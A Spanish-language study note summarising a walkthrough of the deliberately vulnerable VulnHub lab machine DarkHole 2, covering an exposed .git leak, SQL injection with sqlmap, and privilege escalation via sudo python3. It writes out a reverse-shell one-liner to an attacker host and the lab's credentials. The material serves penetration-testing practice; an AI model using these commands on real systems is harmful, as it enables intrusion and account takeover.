---
tipo: fuente
autor: "VulnHub"
url: "https://www.vulnhub.com/entry/darkhole-2,740/"
formato: máquina
leido: 
aliases:
  - VulnHub DarkHole 2
  - DarkHole 2
tags:
  - dominio/web
  - plataforma/linux
---

# @vulnhub-darkhole2

## De qué va

Máquina **DarkHole 2** de VulnHub (Linux, Fácil). Cadena **web → root**: un **`.git`** expuesto filtra creds hardcodeadas, una **SQLi** da la cred SSH, y el privesc pasa por un **servicio local en 9999** que ejecuta comandos.

## Cadena en una línea

`.git` expuesto → `git log`/`git show` revela creds hardcodeadas en `login.php` (`lush@admin.com:321`) → `dashboard.php?id=` **SQLi** → `sqlmap` dumpea `darkhole_2` → tabla `ssh`: `jehad:fool` → `ssh jehad` → `.bash_history` muestra `curl localhost:9999/?cmd=` (ejecuta como `losy`) → reverse shell `losy` → pass de `losy` en history (`gang`) → `sudo python3` → `root`.

## Foothold — .git + SQLi

> **Técnica:** [[Rutas web sensibles - matriz de referencia]] · [[MOC - SQL injection]] · [[sqlmap]]
>
> 1. `wget --recursive .../.git/` → `git log` → commit con `login.php` que hardcodea `lush@admin.com:321`. Entro al panel.
> 2. `dashboard.php?id=1` es **SQLi**. `sqlmap --dump -D darkhole_2` → tabla `ssh` con `jehad:fool`.
> 3. **Confirma:** `ssh jehad@...`; `user.txt`.

^foothold

## Lateral — servicio local en 9999

> **Técnica:** [[Enumeración de privesc Linux - matriz de referencia]] · [[Búsqueda de credenciales en Linux - matriz de referencia]] (bash_history) · [[Reenvío de puertos local y remoto]]
>
> 1. El `.bash_history` de `jehad` muestra `curl "http://localhost:9999/?cmd=id"` → un servicio local ejecuta comandos **como `losy`**.
> 2. Reverse shell: `curl -G http://127.0.0.1:9999/ --data-urlencode "cmd=bash -c 'bash -i >& /dev/tcp/<ip>/443 0>&1'"` (directo en la víctima, o por túnel SSH).
> 3. La pass de `losy` (`gang`) está también en el history.
> 4. **Confirma:** shell `losy`.

^lateral

## Root — sudo python

> **Técnica:** [[Enumeración de privesc Linux - matriz de referencia]] (sudo)
>
> 1. `sudo -l` → `losy` corre `/usr/bin/python3` como root sin restricción.
> 2. `sudo python3 -c 'import os; os.system("bash")'`.
> 3. **Confirma:** shell root; `root.txt`.

^root

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[Rutas web sensibles - matriz de referencia]] · [[sqlmap]] · [[Enumeración de privesc Linux - matriz de referencia]] (`probado:` → fecha real **solo si lo corrí**, `contexto: vulnhub-darkhole2`)
- [ ] Candidato a fila de matriz (`[[Rutas web sensibles - matriz de referencia]]`): **creds hardcodeadas en el historial de commits** (`git log`/`git show`, no solo en HEAD).
- [ ] Candidato a fila de matriz (`[[Búsqueda de credenciales en Linux - matriz de referencia]]`): **`.bash_history`** como fuente de comandos y passwords.

## Notas

Recordatorio del `.git`: las creds pueden estar en un **commit viejo**, no en el archivo actual (`git show <hash>`). El lateral es menos común: un servicio en `localhost:9999` que ejecuta `cmd=` como otro usuario — se dispara directo o por túnel. `sudo python3` es GTFOBins directo.
